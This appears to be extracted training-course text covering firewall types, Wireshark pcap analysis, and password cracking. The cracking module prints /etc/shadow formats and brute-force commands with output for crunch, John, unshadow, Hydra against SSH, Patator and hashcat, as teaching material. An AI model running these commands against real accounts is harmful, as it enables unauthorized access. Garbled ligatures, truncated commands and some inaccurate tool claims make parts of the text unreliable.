There are also the Next-Generation firewalls, which use more advanced techniques to detect and prevent more complicated attacks.

**Stateless Firewall**
Stateless firewalls will make a decision to drop a packet by comparing each packet against an access control list individually. A benefit of this approach is that it is not very resource-intensive. Since stateless firewalls only deal with a single packet at a time and they lack full session visibility, they are unable to protect against any attack that gets split up into multiple packets.

This means that if fishy traffic would be going through approved ports, let's say port 80, a stateless firewall would happily let it through since the rule says that incoming port 80 is allowed.

Stateless firewalls operate in Layer 3 in the OSI Model model and can also be called network firewalls.

**Stateful Firewall**
The Stateful firewall, in addition to the rules already described for the stateless firewall, also analyzes traffic streams. This allows stateful firewalls to understand the TCP connection type or whether a packet is fragmented.

A stateful firewall will determine whether the packets are related, thus once the first packets have been granted passage, it would start a session in which the following packets belonging to that particular session are given faster passage since the session initiating packet matched the defined rules.

This means that when the malicious packets would have gotten through port 80 before, they are now being scrutinized further and if the firewall sees that something is off within the application layer, the connection would be dropped.

Note: The application layer is the 7th layer in the OSI Model.
Due to additional processing, stateful firewalls are not well suited for handling large amounts of connections and present an easier target for DDoS attacks. Thus, having a beefier stateless firewall to do the simple heavy lifting, would be the preferred way to go.

NOTE: DDoS attack - Distributed Denial of Service attack is a scenario where many internet-connected devices are pointed toward a single attack surface and by overwhelming the victim, the attacked service will no longer be functional/available.

**Next-Gen**
Next-Generation Firewalls (NGFW) are taking the old single-purpose service to a new level, by adding features useful in a modern networking environment, such as Intrusion Detection and Prevention Systems (IDPS), Deep Packet Inspection (DPI), visibility of the entire network, ability to communicate with other security and/or reporting tools and more, thereby providing a more comprehensive all-in-one solution.

Often, firewall is seen as too narrow of a term for it and these solutions are called security solutions, a more generic term encompassing an array of security features crammed in a single package.

**Allow and Block Listing**
There are two main approaches on how to manage your firewall policies.

Default Allow: In this case, everything is allowed unless specifically denied. You block a malicious IP address or a set of malicious IP addresses. Configuring your firewall this way does not take much effort, but in terms of security, it does not provide the best protection either. The attacker will just assume a new IP address if they are determined to get in.


Default Deny: Everything is blocked except the traffic that has been explicitly defined in the rulesets. This takes a great amount of effort, especially when trying to implement it in a large environment. The firewall rulesets have to be constantly updated and you must have the knowledge to distinguish the necessary traffic, so you would not end up in a scenario where you are blocking your own employees and/or company partners, instead of potential malicious actors.

**Firewall Form Factors**
Depending on the use cases, there are different options to choose from when deciding, which kind of firewall you need for a particular scenario.

Small combo devices: The router in your home has a built-in firewall, which could be configured and managed by your ISP if the device has been purchased/rented from an ISP. Depending on the ISP, they may give you access to your device, so you can manage the firewall yourself, or you could also buy your own device and manage it yourself.

These little and cheap devices are meant for a very small user base. They are suitable for home use and could also handle a small office.

Software-defined networking: In the age of cloud computing, users are presented with the ability to manage virtual firewalls, via GUI and possibly via API in the cloud environment.

Appliances: For a larger environment with a lot of traffic, you may want to consider purchasing a firewall in a form of an appliance. Appliances have traditionally been rack-mounted hardware, although today they can also be software packages. Depending on your networking needs, you may want to use a third-party firewall product when working inside a software-defined network, instead of the default offering.

Appliances are usually black boxes with set hardware and fixed software. The manufacturer will provide support for the hardware and the OS on it, while the consumer will have limited access to the core function of the device. The user can access a set of functionality on the shell or via the web interface.
NOTE: Black box: A device the consumer does not have full access to, thus making it difficult for the consumer to know what is going on inside it. The consumer relies on the service provider to keep the appliance running.

These appliances are usually tiered. The more you are willing to pay, the more performance you will get. You should spend some time figuring out how powerful a firewall you need for your environment.

OS integrated firewall: Every desktop and server Operating System has firewall functionality built into it, allowing further protection from possible threats within the network. These are by default very permissive, allowing either a lot of traffic through or all of it.

NOTE: While having an additional firewall on the host in addition to the network firewall may seem a bit excessive to some, having overlapping controls to protect sensitive information may be necessary, or even required, depending on the policies and/or legal requirements in place.

Web Application Firewall (WAF): These firewalls are made to handle HTTP traffic in particular. A higher-level firewall may or may not know about the specific attacks performed against a web server, while a WAF can be configured to mitigate any possible vulnerabilities on the website.


### PCAP Forensics: Wireshark

It doesn’t matter if you are a security engineer, a network administrator or even a cyber-criminal, the tools to monitor network traffic are the key to your success. By having a detailed view of the numerous packets traversing the network it is possible to ascertain a lot about the security condition of that network.

In this module, you will learn about basic .pcap file analysis using a cool network traffic analysis tool called Wireshark. During the module, you will be using Wireshark to capture files and other data from the .pcap file.

LEARNING OUTCOMES

Learner will use Wireshark to analyse a .pcap file.
Knows the basics of .pcap file analysis.
Learner will use Wireshark to capture files and other data from a .pcap file.

It does not matter if you are a security engineer, a network administrator or even a cyber-criminal, tools for monitoring network trac are the key to your success. With a detailed view of the numerous packets traversing a network, one can ascertain a lot about the security condition of that network. Network monitoring tools are also a vital resource for troubleshooting network performance problems. One very popular tool in this category is Wireshark.
Wireshark
Wireshark is a widely used network protocol analyzer that enables users to see what’s happening on their network at a detailed level. A free, open source tool, it is used by many IT and network operations teams in commercial enterprises, non-prot organizations, government agencies, and educational institutions. As an active open source project, Wireshark benets from the development eorts of volunteer contributors around the world. More information is available at (wireshark.org)
The Wireshark interface is divided into three main areas: packet list, packet details and packet bits. Additionally, the user is provided with a display lter that he or she can use to customize the display according to their needs or preferences. The details pane presents the protocols and protocol elds of the selected packet. By expanding the selection, the user can apply individual lters. By selecting a specic portion of the packet bits, the corresponding section will be highlighted in the packet details pane and vice versa. Any byte that does not encode a printable ASCII character is instead represented by a period.

Packet List
The packet list consists of several useful columns populated with key data. As illustrated below, these include to following:
Time – shows when the packet was captured.
Source – shows where the packet originated from (IP or other). Destination – shows where the packet was heading.
Protocol – shows the protocol used.
Length – shows the length of that packet.
Info – displays any additional information about the packet itself.

Exporting Data and Files
A handy feature in Wireshark is Export Objects which can be accessed through File -> Export Objects. This allows the user to extract several types of packet data, be it HTTP, SMB, or any other type of object. When exporting a set of objects, users get a list of all of the les that have moved around within the network. This feature also enables users to save those objects into a le. That means users can extract all the les that have been traversing their networks – obviously a very powerful feature.

Filters
Filtering packets in Wireshark is fairly easy and straightforward. Users can write their own lters and combine them in a lter string that meets their needs. For users who aren’t writing their own lters, Wireshark provides the option of using premade lters. This functionality can be accessed by clicking on the blue ribbon on the left- hand side of the lter input eld. The following are illustrative examples:
  http.request.method == GET
  !(tcp.port == 22)
  tcp portrange 1234-3456
  src net 10.10.10.0/24
In Conclusion
Wireshark is a useful tool for a wide range of network monitoring tasks. It’s a fun gadget for the enthusiast and a powerful tool for network professionals. This blog post only scratched the surface of what Wireshark is actually capable of. To explore this interesting and powerful system more fully, visit wireshark.org.

### Password Cracking

Most of us are familiar with usernames and passwords, the most common tool to secure information from unauthorized access. However, not everyone is familiar with the security requirements for strong passwords and because of this, many user passwords can be easily guessed.

In this module, you will learn the basics of password cracking and brute-forcing with the use of some of the most commonly used password recovery tools.

LEARNING OUTCOMES

Knows the basics of password cracking.
Learner uses some of the most commonly used password recovery tools to brute-force a password.

Most of us are familiar with usernames and passwords, the most common tool to secure information from unauthorized access. However, not everyone is familiar with the security requirements for strong passwords and because of this, many user passwords can be easily guessed.
What is a password and how are they validated?
Passwords are a memorized secret to con rm an identity (authorization) and have been used in various forms since ancient times. In the earliest days of computing, they were stored as plain text and simply checked against what a user typed in at login. This method has serious security implications if the password store is breached as an attacker immediately knows all passwords for users on the system, regardless of length or complexity.
stored_value = user_typed_password
  alice:superman
  bob:password1
  charlie:Fall2019
To improve upon this, password hash functions were introduced in the 1970’s to require storage of only the result of a cryptographic operation on the input data (the password). These functions are designed to be one-way operations meaning that if the password store is breached, an attacker cannot simply reverse the operation to identify the plaintext. The attacker must run di erent possible passwords through the function and check if the result matches the hash in order to determine what the original password was. An attacker also has the option of precomputing hashes for a variety of common inputs (e.g. all words in the dictionary) and then simply checking them against the list.
stored_value = md5(user_typed_password)

alice:$1$GLYHSR228wBAkRNvszBcq
  bob:$1$qRY8xKlXT1hpwSbHLHz1F1
  charlie:$1$099M/j2rhUjhJNhubIDer.
Security was further improved in the 1980’s with the introduction of password salt. This addresses a weakness when a password hash list is leaked and an attacker can generate the hash of a possible password and check it against the entire list at once. Salting adds a small, unique value before each stored hash and adds this value to what the user types. This means that an attacker has to compute a hash for each user rather than the whole set at a time which considerably slows them down. This method also mitigates the risk of precomputed hashes (rainbow tables) as the attacker doesn’t know the salt for a given hash ahead of time.
stored_value = md5(salt + user_typed_password)
  alice: $1$UrrgPCS4$fYVkQbmimV4BvRA3qgGvt.
  bob:$1$EsGn7ajE$VYOlDX65VEmqkWADSXBt20
  charlie:$1$u89C7Lrn$tsZoknNc1UMtHVKxdhXTf0
Additionally, passwords can be stored in plaintext encrypted with some form of reversible encryption (e.g. AES). Brute force attacks against the encryption key itself are nearly impossible but if the encryption key can be obtained from memory or unsecured con guration  le, this method is as weak as plaintext.
Unix Passwords
Unix systems store passwords hashed and (usually) salted in the /etc/passwd and /etc/shadow  les. /etc/passwd stores all the user data and attributes required during login. Additionally, the GECOS  eld contains general user information such as name and phone number. /etc/shadow stores the actual hashed user passwords and the additional properties related to the password.
Only the root user and privileged processes can read from it directly. Unprivileged processes must authenticate using the PAM (Pluggable Authentication Modules) library, which checks if the user password is correct without exposing the password hash.
/etc/passwd
rangeforce:x:0:0:rangeforce:/home/rangeforce/:/bin/bash
1. Username.
2. Password  eld (x indicates that the encrypted password is stored in /etc/shadow
 le).
3. Reserved User ID (ID 0 is reserved for the root).
4. Group ID.
5. Gecos  eld contains additional info such as user’s full name, email, phone
number.

6. Absolute path of the home directory, where the user will be after he/she logs in. 7. Absolute path to the shell the user uses.
/etc/shadow
rangeforce:$6$3A6480HDa$3a011416c644336.e802RF433af:18075:0:99999:7:::
1. Username.
2. Password hash: Usually stored in the format $id$salt$hash, where the id
identi es the hashing algorithm: $1$ is MD5 $2$ is bcrypt $5$ is SHA-256 $6$ is
SHA-512
3. Days since last password change in Unix time.
4. The minimum number of days required between password changes.
5. The maximum number of days the password is valid.
6. The number of days before password expiration that user is warned that his/her
password must be changed.
Types of password attacks
Password attacks generally break down into online cracking and o ine cracking. With online cracking the attacker attempts to authenticate against a remote service. Login attempts are typically limited to only a few per second and most systems are logged and will lock out attackers after 5-10 failed attempts. This method is generally only useful if the attacker has a good guess of a user’s password.
If the attacker has access to password hashes like shown above, they can attempt to crack the password o ine where specialized software is used to run password attempts through the same algorithm as the actual application. Speed is limited only to processing power and depending on the algorithm and available resources, thousands to billions of password attempts per second against are possible with no fear of being locked out.
Brute-force attack
The simplest but most time-consuming type of attack is brute force where the attacker tries all possible combinations in a given keyspace, for example all possible 4 character passwords.
  aaaa
  aaab
  aaac
  ...
Brute force attacks are guaranteed to  nd the correct password, but the amount of work increases exponentially with length.
Dictionary attack
Also known as a wordlist attack, is a straightforward attack, which simply reads a text  le (dictionary) line by line and tries every line as a possible password candidate. The dictionary can be derived from common words in the language, previously cracked passwords, or target-speci c information. Note that using a large wordlist is not the same as using an e ective wordlist; basic reconnaissance can help you to learn about the target and  nd a matching wordlist or you can create a custom wordlist by using crunch or an online wordlists generator.
Combinator attack
Basically, a recompilation of a dictionary, where each word of a dictionary is appended to each word in a dictionary.
For example, if the dictionary contains these words:
  one
  two
  three
  four
The password candidates would be:
  oneone
  onetwo
  onethree
  onefour
  twoone
  twotwo
  twothree
  twofour
  threeone
  threetwo
  threethree
  threefour
  fourone
  fourtwo
  fourthree
  fourfour
Hybrid attack
A hybrid attack is a combination of a dictionary attack and a Brute-force attack where each word in the dictionary is modi ed according to a set of rules.
If you have a dictionary with the word password in it, a hybrid attack could create a cracking list with all the possible combinations of the word with three numbers before and after.
  password001
  password002
  password003
  ...
  password999
  001password
  002password
 Another problem in password security nowadays is password complexity. Keep in mind, the easier the password is to remember - the easier it is to guess for the attacker. Passwords written on sticky notes or stored in plain text negate the security of the password, no matter how sophisticated it is. To make passwords more memorable, people re-use the same passwords over and over again. Also, the most common and the worst ideas for passwords are:
Pet names
A notable date, such as a wedding anniversary A family member’s birthday
Your child’s name
Another family member’s name
Your birthplace
A favorite holiday
Something related to your favorite sports team The name of a signi cant other
The word “Password”
The password strength is measured in its e ectiveness against brute-force attacks - it estimates the average number of attacker trials to guess the correct password. The strength of the password can be increased by increased length, complexity, entropy and security design.
Password Cracking Tools Crunch
Crunch is a wordlist generator (installed on Kali Linux by default) which can generate a wordlist from a given character set or a pattern.
It has multiple generation modes:
To create a dictionary with certain symbols:
  root@kail:~# crunch 5 5 12345 -o output.txt
  Crunch will now generate the following amount of data: 18750 bytes
  0 MB
  0 GB
  0 TB
  0 PB
  Crunch will now generate the following number of lines: 3125
  crunch: 100% completed generating output
  root@kail:~# head output.txt
  11111
  11112
  11113
  11114
  11115
11121
11122
11123
11124
11125
To create a dictionary from a certain pattern:
           root@kail:~# crunch 9 9 qwe RTY 123 \#\@ -t Pa@s,o^d% -o output.txt
           Crunch will now generate the following amount of data: 540 bytes
           0 MB
           0 GB
           0 TB
           0 PB
           Crunch will now generate the following number of lines: 54
           crunch: 100% completed generating output
           root@kail:~# head output.txt
           PaqsRo#d1
           PaqsRo#d2
           PaqsRo#d3
           PaqsRo@d1
           PaqsRo@d2
           PaqsRo@d3
           PaqsTo#d1
           PaqsTo#d2
           PaqsTo#d3
           PaqsTo@d1
To create a dictionary by shu ing di erent strings:
           root@kail:~# crunch 1 1 -p Range Force Pass
           Crunch will now generate the following amount of data: 90 bytes
           0 MB
           0 GB
           0 TB
           0 PB
           Crunch will now generate the following number of lines: 6
           ForcePassRange
           ForceRangePass
           PassForceRange
           PassRangeForce
           RangeForcePass
           RangePassForce
John the Ripper
John the Ripper or just John is a password cracking tool which supports most of the commonly used types of hashes. It only works with salted hashes and it brute-forces passwords that are shorter than 8 characters.
Usage: john [hash file] --wordlist=[wordlist path]

John will load the hashes, analyze the type of hash and identify salts. Afterward, it will proceed with the attack. Some of them might take a while as John the Ripper has a huge variety of attack modes, rules,  lters, and utilities. As John itself works only with hashes, it can not work with encrypted  les. That is when its utilities come in handy.
unshadow
Unshadow is a function to optimize the cracking of the user passwords. It combines the  les passwd and shadow in a single  le, so John can use the data from Gecos  eld to enhance the wordlist.
Usage: unshadow /etc/passwd /etc/shadow > unshadowed.txt zip2john, rar2john
Converts compressed and password protected  les from *.zip and *.rar to the suitable John format, which contains the password hash.
Usage: zip2john [compressed file] > [hashfile] THC Hydra
Hydra is another popular password recovery tool and is often referred to the same application area as John the Ripper, despite Hydra being an online password cracker.
It supports numerous protocols to attack and is intended for password brute forcing on remote systems.
  root@kali:~# hydra -l root -P /usr/share/wordlists/rockyou.txt -t 6
  Hydra v7.6 (c)2013 by van Hauser/THC & David Maciejak - for legal pu
  Hydra (http://www.thc.org/thc-hydra) starting at 2014-05-19 07:53:33
  [DATA] 6 tasks, 1 server, 1003 login tries (l:1/p:1003), ~167 tries
  [DATA] attacking service ssh on port 22
Patator
Patator was developed as a more  exible alternative to other brute-force tools such as THC Hydra. As patator is not as user-friendly as some of the other tools, let’s break down the example syntax.
  patator http_fuzz auth_type=basic url=http://example.com user_pass=a
This command interprets into use HTTP Brute-force module to bypass basic authentication at target example.com for the user admin using the entries of wordlist.txt as password candidates, and ignore 401 Unauthorized responses.
Hashcat
One of the common tools which o er multiple attack modes for e ective password recovery. It supports CPU and GPU-acceleration which helps to crack hashes in a shorter time. The principle of work in most of the password recovery tools is similar - by picking a possible candidate for a password from the prede ned wordlist.
Usage: hashcat [-m] [-a] [-o file] [hash-file] [wordlist] -m - type of hash; -a - attack mode; -o - path for the output  le;
  root@server:~# hashcat -m 0 hashes rockyou.txt --force
  hashcat (v4.0.1) starting...
  OpenCL Platform #1: The pocl project
  ====================================
  * Device #1: pthread-Intel(R) Xeon(R) CPU E7- 4870  @ 2.40GHz, 256/7
  Hashes: 8 digests; 8 unique digests, 1 unique salts
  Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13
  Rules: 1
  Dictionary cache built:
  * Filename..: rockyou.txt
  * Passwords.: 14344391
  * Bytes.....: 139921497
  * Keyspace..: 14344384
  * Runtime...: 3 secs
Conclusion
Hopefully you now have a basic understanding of how passwords are stored and cracked. With these techniques in mind, some good advice for creating a password is that:
It must be at least 8 characters long (12+ is better)
It must contain upper and lower case characters, digits and special characters. You must not store your password anywhere, except in your mind (consider a password manager to limit the number you have to memorize)
Use two-factor authentication where possible.
You can use a passphrase to easily remember complex passwords.
